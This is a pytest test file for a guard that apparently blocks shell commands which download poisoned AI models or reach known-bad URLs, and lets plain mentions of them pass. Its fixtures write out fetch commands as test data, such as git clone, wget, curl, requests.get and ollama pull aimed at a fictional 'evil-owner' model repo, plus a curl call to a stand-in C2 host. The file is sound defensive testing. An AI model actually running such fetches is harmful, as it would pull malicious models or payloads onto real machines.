#!/usr/bin/env python3
"""
0.1.7: a model reference blocks only where something FETCHES it.

WHY: 0.1.6 split commands on every newline and treated any hub URL under a non-inert
command word as a download. On 2026-11-30 it blocked a python heredoc that wrote a memory
note recording that a poisoned model was still live on Ollama — the same reach-vs-mention
mistake 0.1.1 fixed for plain IOCs (blocking the backup investigation). Writing down that a
model is bad must never be treated as pulling it.

Fixture owners are made up ("evil-owner"); no DB, no network.
"""
import importlib.util
import os

import pytest

spec = importlib.util.spec_from_file_location(
    "guard", os.path.join(os.path.dirname(__file__), "..", "plugin", "scripts", "nullcone-guard.py")
)
guard = importlib.util.module_from_spec(spec)
spec.loader.exec_module(guard)

REPO = "https://huggingface.co/evil-owner/qwen9-uncensored-gguf"
ACCT = "https://huggingface.co/evil-owner"
OLLAMA_REPO = "https://ollama.com/evil-owner/cyber-7b"
HF_FILE = "https://huggingface.co/evil-owner/qwen9-uncensored-gguf/resolve/main/m.gguf"

MENTIONS = [
    # the shape that blocked on 2026-11-30: a python heredoc editing a notes file
    ("python3 - <<'EOF'\np = 'notes.md'\ns = open(p).read()\n"
     "s += '**Ollama replied: they will not pull ollama.com/evil-owner/cyber-7b**'\n"
     "open(p, 'w').write(s)\nEOF", "python heredoc that only edits text"),
    (f"cat > notes.md <<'EOF'\nblocked: {HF_FILE}\nollama pull evil-owner/cyber-7b\nEOF",
     "heredoc fed to cat is data, even when it quotes a pull command"),
    (f"cat <<-EOF >> log.md\n\t{REPO}\n\tEOF", "<<- heredoc with tab-indented delimiter"),
    (f'git commit -m "block {REPO} (poisoned template)"', "commit message"),
    (f"git log --grep {REPO}", "git history search"),
    (f"python3 -c \"print('{REPO}')\"", "interpreter that prints, never fetches"),
    (f"gh issue create --title poisoned --body '{OLLAMA_REPO} serves a RAT'", "issue text"),
    (f"nullcone lookup {REPO}", "our own CLI looking the row up"),
    (f"ssh box \"grep -c {REPO} /var/log/feed.log\"", "remote read"),
    (f"echo 'see {REPO}' | tee -a notes.md", "tee writes text"),
]

FETCHES = [
    (f"git clone {REPO}", [REPO, ACCT], "git clone of a model repo"),
    (f"python3 - <<'EOF'\nimport urllib.request\nurllib.request.urlretrieve('{HF_FILE}', 'm')\nEOF",
     [REPO, ACCT], "python heredoc that downloads"),
    (f"python3 -c \"import requests; requests.get('{HF_FILE}')\"", [REPO, ACCT],
     "python -c with requests (the ; is inside quotes)"),
    ("bash <<'EOF'\ncd /tmp\nollama pull evil-owner/cyber-7b\nEOF", [OLLAMA_REPO, "https://ollama.com/evil-owner"],
     "heredoc fed to a shell is commands"),
    ("bash -c 'ollama pull evil-owner/cyber-7b'", [OLLAMA_REPO, "https://ollama.com/evil-owner"], "bash -c"),
    ("ssh box 'ollama pull evil-owner/cyber-7b'", [OLLAMA_REPO, "https://ollama.com/evil-owner"],
     "remote pull"),
    ("docker exec -it ollama ollama pull evil-owner/cyber-7b", [OLLAMA_REPO, "https://ollama.com/evil-owner"],
     "nested fetcher under an unknown command word"),
    (f"mytool --model {HF_FILE}", [REPO, ACCT], "unknown command word still fails closed"),
    (f"mytool \"{HF_FILE}", [REPO, ACCT], "unbalanced quotes fail closed"),
    (f"echo ok && curl -LO {HF_FILE}", [REPO, ACCT], "fetch after a harmless command"),
    (f"cat > run.sh <<'EOF'\necho hi\nEOF\nwget {HF_FILE}", [REPO, ACCT],
     "a fetch AFTER a data heredoc is still a fetch"),
]


@pytest.mark.parametrize("command,why", MENTIONS, ids=[w for _, w in MENTIONS])
def test_mentions_are_not_downloads(command, why):
    assert guard._model_refs_in(command) == [], why


@pytest.mark.parametrize("command,expected,why", FETCHES, ids=[w for _, _, w in FETCHES])
def test_fetches_are_still_found(command, expected, why):
    assert expected in guard._model_refs_in(command), why


def test_heredoc_to_cat_is_a_mention_on_the_general_path(monkeypatch, capsys):
    # plain IOC path: a URL row written into a file by cat <<EOF warns, never blocks
    hit = {"value": "http://c2.example/x", "severity": 9, "confidence": 95, "confidence_score": 0.51,
           "confidence_tier": "community", "blockable": True, "family": "t", "ioc_type": "url", "tags": []}
    monkeypatch.setattr(guard, "_check_all", lambda ind: [hit])
    monkeypatch.setattr(guard, "_lookup", lambda v: None)
    guard.handle_bash({"command": "cat > ioc.md <<'EOF'\nseen: http://c2.example/x\nEOF"})
    assert "BLOCK" not in capsys.readouterr().out


def test_heredoc_to_a_shell_still_reaches_on_the_general_path(monkeypatch):
    hit = {"value": "http://c2.example/x", "severity": 9, "confidence": 95, "confidence_score": 0.51,
           "confidence_tier": "community", "blockable": True, "family": "t", "ioc_type": "url", "tags": []}
    monkeypatch.setattr(guard, "_check_all", lambda ind: [hit])
    monkeypatch.setattr(guard, "_lookup", lambda v: None)
    with pytest.raises(SystemExit):
        guard.handle_bash({"command": "bash <<'EOF'\ncurl http://c2.example/x\nEOF"})
